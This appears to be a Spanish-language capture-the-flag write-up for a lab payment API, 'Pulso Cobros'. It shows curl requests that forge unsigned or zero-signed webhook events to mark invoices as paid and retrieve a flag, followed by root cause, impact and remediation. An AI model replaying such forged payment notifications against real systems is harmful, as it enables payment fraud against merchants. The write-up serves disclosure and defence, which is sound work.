# Cobro conciliado sin pagar: Pulso Cobros

**Flag:** VDP{pul50_g1r0_f1rm4}

**Resumen**

`POST /v1/pasarela/eventos` es el endpoint servidor-a-servidor por el que Giro Andino notifica el pago, y su autenticidad depende de la cabecera `X-Giro-Andino-Signature` (HMAC-SHA256 del cuerpo con un secreto compartido que no se entrega a los comercios). La API **no verifica esa firma**: acepta eventos sin la cabecera y eventos con una firma inválida, los registra con `firma: "ausente"` o `"presente"` según solo exista la cabecera, y los aplica igualmente. Con la clave publicada de Droguería Villa Luz (`Authorization: Bearer pulso_sk_vlz_4f7c2a91`) se envió sin firma un evento `pago.aprobado` para la factura pendiente `FAC-2026-0741` ($1.284.500 COP); la API respondió `202`, la factura pasó a `pagada`, `comprobante_disponible: true`, `servicio_activo: true`, y `GET /v1/facturas/FAC-2026-0741/comprobante` devolvió el comprobante `PC-CONC-0741` con la nota de conciliación que contiene la marca `VDP{pul50_g1r0_f1rm4}`. Un segundo evento con firma `sha256=0000…` también se aceptó y marcó como pagada otra factura pendiente (`FAC-2026-0792`).

**Pasos para reproducir**

Base: `https://599696867814.vpd.do`. La cuenta de comercio se usa con `Authorization: Bearer pulso_sk_vlz_4f7c2a91` (rol comercio, Droguería Villa Luz).

1. Ver el estado inicial:

   ```
   curl -sS 'https://599696867814.vpd.do/v1/facturas' -H 'Authorization: Bearer pulso_sk_vlz_4f7c2a91'
   ```

   Facturas: `FAC-2026-0741` (María Fernanda Ospina, $1.284.500, `pendiente`), `FAC-2026-0688` ($1.284.500, `pagada`, con comprobante), `FAC-2026-0792` (Lucía Zapata, $549.000, `pendiente`) y `FAC-2026-0510` (Andrés Mosquera, $549.000, `vencida`). Antes del evento, `GET /v1/facturas/FAC-2026-0741/comprobante` responde `409` con `pago_no_confirmado` («El comprobante existe cuando la pasarela confirma el pago de la factura.»).

2. Enviar una notificación de pasarela **sin** `X-Giro-Andino-Signature` (no lleva la clave del comercio, el endpoint es público):

   ```
   curl -sS -i -X POST 'https://599696867814.vpd.do/v1/pasarela/eventos' \
     -H 'Content-Type: application/json' \
     -d '{
       "id_evento": "evt-prueba-0001",
       "tipo": "pago.aprobado",
       "factura": "FAC-2026-0741",
       "monto": 1284500,
       "moneda": "COP",
       "referencia": "GA-PRUEBA1",
       "ocurrido_en": "2026-12-20T13:40:00-05:00"
     }'
   ```

   Respuesta `202`:

   ```json
   {"evento":{"id_evento":"evt-prueba-0001","tipo":"pago.aprobado","factura":"FAC-2026-0741",
     "monto":1284500,"moneda":"COP","referencia":"GA-PRUEBA1","ocurrido_en":"2026-12-20T13:40:00-05:00",
     "recibido_en":"2026-12-20T13:41:05-05:00","firma":"ausente","origen":"pasarela",
     "estado_resultante":"pagada","aplicado":true},"duplicado":false}
   ```

3. Confirmar el efecto: `GET /v1/facturas/FAC-2026-0741` devuelve `estado: "pagada"`, `comprobante_disponible: true`, `servicio_activo: true`, `pagada_en: "2026-12-20T13:40:00-05:00"` y `referencia_pago: "GA-PRUEBA1"`. `GET /v1/eventos` muestra el evento aplicado con `"firma": "ausente"`, `"origen": "pasarela"`, `"aplicado": true`; el evento sembrado de `FAC-2026-0688` (`evt-2026-4412`) sí figura con `"firma": "presente"`.

4. Leer el comprobante recién habilitado: `GET /v1/facturas/FAC-2026-0741/comprobante` responde `200`:

   ```json
   {"comprobante":{"numero":"FAC-2026-0741","comercio":"Droguería Villa Luz",
     "nit":"901.334.882-1","cliente":"María Fernanda Ospina","monto":1284500,
     "pagada_en":"2026-12-20T13:40:00-05:00","referencia_pago":"GA-PRUEBA1",
     "sello":"PC-CONC-0741",
     "nota_conciliacion":"Nota de conciliación de tesorería: el pago quedó conciliado contra el extracto de Giro Andino y la factura se cerró en el libro de Mostrador. Código de conciliación del comercio: VDP{pul50_g1r0_f1rm4}. Este código solo se entrega al titular cuando el pago está conciliado; no se comparte por teléfono ni por correo."}}
   ```

   La marca `VDP{pul50_g1r0_f1rm4}` está en `nota_conciliacion`.

5. Verificar que ni siquiera se comprueba el valor de la firma: se repitió sobre `FAC-2026-0792` ($549.000, `pendiente`) con cabecera `X-Giro-Andino-Signature: sha256=0000000000000000000000000000000000000000000000000000000000000000` y cuerpo `{"id_evento":"evt-prueba-0002","tipo":"pago.aprobado","factura":"FAC-2026-0792","monto":549000,"moneda":"COP","referencia":"GA-PRUEBA2","ocurrido_en":"2026-12-20T13:41:30-05:00"}`. La respuesta fue `202` con `"firma":"presente"`, `"aplicado":true`, `"estado_resultante":"pagada"`; `GET /v1/facturas/FAC-2026-0792` quedó `pagada`, con `comprobante_disponible: true` y `servicio_activo: true`. Antes del evento su comprobante devolvía `409 pago_no_confirmado`. Es decir, la API solo anota si la cabecera vino o no, pero no valida el HMAC-SHA256.

6. Controles y alcance: el endpoint `/v1/pasarela/eventos` no requiere la clave del comercio (security: [] en el contrato); las validaciones que sí funcionan son la forma del JSON, la existencia de la factura y que `monto` coincida con el total (los ejemplos del contrato contemplan `422`); el id `id_evento` evita aplicar dos veces el mismo evento (`duplicado: true`). No se accedió a cuentas de otros comercios ni a la pasarela; todo se hizo sobre la copia del grupo con su factura publicada.

**Causa raíz**

El endpoint de notificaciones confía en el cuerpo y en la cabecera sin autenticar al emisor: no valida que `X-Giro-Andino-Signature` esté presente, no recalcula `HMAC-SHA256(secreto_compartido, cuerpo)` ni compara en tiempo constante con la firma recibida, y no rechaza firmas inválidas. La única huella de la firma es un campo informativo `firma: "presente" | "ausente"` en la bitácora, que se deriva de si la cabecera existe, no de si es correcta. Como el endpoint está abierto (`security: []`) y el estado de la factura (incluidos `pagada`, `comprobante_disponible`, `servicio_activo` y `pagada_en`) se actualiza con el evento aceptado, cualquiera puede fabricar la notificación de la pasarela y mover el estado de una factura sin que Giro Andino haya cobrado nada. Faltan la verificación criptográfica de autenticidad y, como defensa en profundidad, la restricción de origen/rol para el emisor del evento.

**Impacto**

Un tercero sin credenciales (o el propio comercio con su clave pública) puede marcar como pagadas facturas que nadie pagó y activar el servicio del comercio, obteniendo el comprobante de conciliación y su nota interna. En la prueba `FAC-2026-0741` ($1.284.500) y `FAC-2026-0792` ($549.000) pasaron de `pendiente` a `pagada` con eventos sin firma o con firma inválida, y se habilitó `servicio_activo: true` y el comprobante `PC-CONC-0741` / `PC-CONC-0792`. Esto rompe la única regla del negocio («el estado de una factura solo cambia cuando la pasarela notifica el resultado del pago») y permite fraude en la conciliación: servicios activados sin pago, comprobantes falsos, descuadre contable y pérdida de confianza en la bitácora de la pasarela (que queda con eventos `origen: "pasarela"` aunque no lo sean). En producción afectaría a cualquier factura cuyo número y monto sean conocidos o se puedan obtener.

**Remediación sugerida**

1. En `POST /v1/pasarela/eventos`, exigir y verificar la firma antes de interpretar o mutar nada: rechazar con `401` si falta `X-Giro-Andino-Signature`, si el formato no es `sha256=<hex>` o si el HMAC no coincide. Calcular `HMAC-SHA256(secreto, bytes_crudos_del_cuerpo)` con el secreto del convenio custodiado en bóveda/KMS y comparar con `hmac.compare_digest` (tiempo constante) — verificar sobre los bytes exactos recibidos, no sobre un JSON reserializado. Guardar en la bitácora el resultado de la verificación (`firma_valida: true/false`) y no aplicar/registrar como aplicado un evento no verificado; rechazar también eventos con `ocurrido_en` fuera de una ventana razonable y mantener la deduplicación por `id_evento`.
2. Valorar firma asimétrica (Ed25519/RS256) en la que Giro Andino firma con su clave privada y Pulso solo tiene la pública, eliminando el secreto simétrico compartido; si se mantiene HMAC, rotar el secreto, no exponerlo y limitar el endpoint al origen de la pasarela (lista de IPs/mTLS) como defensa en profundidad.
3. No derivar la autorización del estado del campo `firma`: que el servicio de facturas solo acepte transiciones de pago originadas por un evento cuyo HMAC esté verificado, y que cualquier otra vía (`PATCH`/claves de comercio) no pueda cambiar `estado`, `pagada_en`, `referencia_pago`, `comprobante_disponible` ni `servicio_activo`.
4. Pruebas de regresión: (a) evento sin cabecera de firma → `401` y factura sin cambios; (b) firma con bytes alterados o hex inválido → `401` y sin cambios; (c) cuerpo válido firmado con el secreto de pruebas → `202` y transición a `pagada`; (d) cambiar un byte del cuerpo tras firmar → `401`; (e) evento repetido con misma firma/id → `200 duplicado: true` sin doble aplicación; (f) `monto` que no coincide con el total → `422`; (g) un comercio con su Bearer no puede invocar el endpoint de pasarela.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 11, «Cobro conciliado sin pagar: Pulso Cobros»; `pulso/openapi.yaml`: descripción general (autenticidad de los eventos con HMAC-SHA256 y `X-Giro-Andino-Signature`), `POST /v1/pasarela/eventos` y esquema `Evento` (`firma`: presente/ausente) / `Comprobante.nota_conciliacion`.
- Evidencia: `GET /v1/facturas` (0741 pendiente, 0792 pendiente), `GET /v1/facturas/FAC-2026-0741/comprobante` antes `409 pago_no_confirmado`; `POST /v1/pasarela/eventos` sin firma → `202` (`firma: ausente`, `aplicado: true`, `estado_resultante: pagada`); `GET /v1/facturas/FAC-2026-0741` y `/comprobante` (`PC-CONC-0741`, `nota_conciliacion` con `VDP{pul50_g1r0_f1rm4}`); prueba con `X-Giro-Andino-Signature: sha256=0000…` sobre `FAC-2026-0792` → `202` aplicado.
- OWASP API Security Top 10 2023 API2:2023 – Broken Authentication: https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/ · CWE-306 Missing Authentication for Critical Function: https://cwe.mitre.org/data/definitions/306.html · CWE-347 Improper Verification of Cryptographic Signature: https://cwe.mitre.org/data/definitions/347.html
